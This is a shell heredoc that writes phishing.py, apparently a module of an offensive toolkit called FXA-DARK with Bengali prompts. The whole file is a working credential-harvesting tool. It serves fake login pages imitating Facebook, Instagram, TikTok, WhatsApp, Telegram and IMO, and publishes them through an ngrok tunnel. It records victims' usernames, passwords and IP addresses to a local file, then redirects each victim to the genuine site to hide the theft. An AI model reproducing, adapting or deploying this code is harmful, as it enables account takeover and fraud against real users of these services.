cat > ~/FXA-DARK/modules/phishing.py << 'EOF'
import os
import threading
import time
from flask import Flask, request, redirect
from pyngrok import ngrok

GREEN  = "\033[92m"
CYAN   = "\033[96m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

CRED_LOG = "/sdcard/FXA-DARK/credentials.txt"
os.makedirs("/sdcard/FXA-DARK", exist_ok=True)

PAGES = {
    "facebook" : {"label":"FACEBOOK",  "color":"#1877F2", "redirect":"https://facebook.com"},
    "instagram": {"label":"INSTAGRAM", "color":"#E1306C", "redirect":"https://instagram.com"},
    "tiktok"   : {"label":"TIKTOK",    "color":"#010101", "redirect":"https://tiktok.com"},
    "whatsapp" : {"label":"WHATSAPP",  "color":"#25D366", "redirect":"https://web.whatsapp.com"},
    "telegram" : {"label":"TELEGRAM",  "color":"#2CA5E0", "redirect":"https://web.telegram.org"},
    "imo"      : {"label":"IMO",       "color":"#0099FF", "redirect":"https://imo.im"},
}

app = Flask(__name__)
current_platform = "facebook"

def build_page(platform):
    p = PAGES[platform]
    return f'''<!DOCTYPE html>
<html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{p["label"]}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{background:#f0f2f5;font-family:sans-serif;min-height:100vh;
display:flex;align-items:center;justify-content:center;padding:20px}}
.card{{background:#fff;border-radius:16px;padding:36px 32px;
width:100%;max-width:400px;text-align:center;
box-shadow:0 4px 24px rgba(0,0,0,0.12)}}
.brand{{font-size:1.8rem;font-weight:800;color:{p["color"]};
letter-spacing:2px;margin-bottom:8px}}
.sub{{color:#888;font-size:0.9rem;margin-bottom:28px}}
input{{width:100%;padding:13px 16px;border:1.5px solid #ddd;
border-radius:10px;font-size:0.95rem;margin-bottom:14px;outline:none}}
input:focus{{border-color:{p["color"]}}}
.btn{{width:100%;padding:13px;border:none;border-radius:10px;
background:{p["color"]};color:#fff;font-size:1rem;
font-weight:700;cursor:pointer}}
</style></head>
<body><div class="card">
<div class="brand">{p["label"]}</div>
<div class="sub">Log in to your account</div>
<form method="POST" action="/login">
<input type="hidden" name="platform" value="{platform}">
<input type="text" name="username" placeholder="Email or username" required>
<input type="password" name="password" placeholder="Password" required>
<button class="btn" type="submit">Log In</button>
</form></div></body></html>'''

@app.route('/')
def home():
    return build_page(current_platform)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username','')
    password = request.form.get('password','')
    platform = request.form.get('platform','')
    ip       = request.remote_addr
    entry = (
        f"\n[{time.strftime('%Y-%m-%d %H:%M:%S')}]\n"
        f"  Platform : {platform.upper()}\n"
        f"  Username : {username}\n"
        f"  Password : {password}\n"
        f"  IP       : {ip}\n"
        f"{'─'*44}\n"
    )
    with open(CRED_LOG, "a") as f:
        f.write(entry)
    print(GREEN + BOLD + "\n  [★ CREDENTIALS CAPTURED ★]" + RESET)
    print(CYAN + entry + RESET)
    return redirect(PAGES[platform]["redirect"])

def start_phishing(platform):
    global current_platform
    current_platform = platform
    p = PAGES[platform]
    print(CYAN + BOLD + f"\n  {p['label']} Phishing চালু হচ্ছে...\n" + RESET)
    PORT = 9090
    try:
        tunnel  = ngrok.connect(PORT, "http")
        pub_url = tunnel.public_url
    except Exception as e:
        print(RED + f"  [!] ngrok error: {e}" + RESET)
        print(CYAN + "  Run: ngrok config add-authtoken YOUR_TOKEN" + RESET)
        input(GREEN + "\n  Enter চাপুন..." + RESET)
        return
    server = threading.Thread(
        target=lambda: app.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False),
        daemon=True
    )
    server.start()
    time.sleep(1)
    print(GREEN + BOLD + f"""
  ╔══════════════════════════════════════╗
  ║  PHISHING LINK READY                 ║
  ╠══════════════════════════════════════╣
  ║  Link : {pub_url}
  ╠══════════════════════════════════════╣
  ║  Credentials → {CRED_LOG}
  ╚══════════════════════════════════════╝
""" + RESET)
    print(RED + "  [*] Waiting... CTRL+C দিয়ে বন্ধ করুন\n" + RESET)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(GREEN + "\n  [*] বন্ধ হয়েছে।" + RESET)
        ngrok.disconnect(pub_url)
    input(GREEN + "\n  Enter চাপুন..." + RESET)
EOF
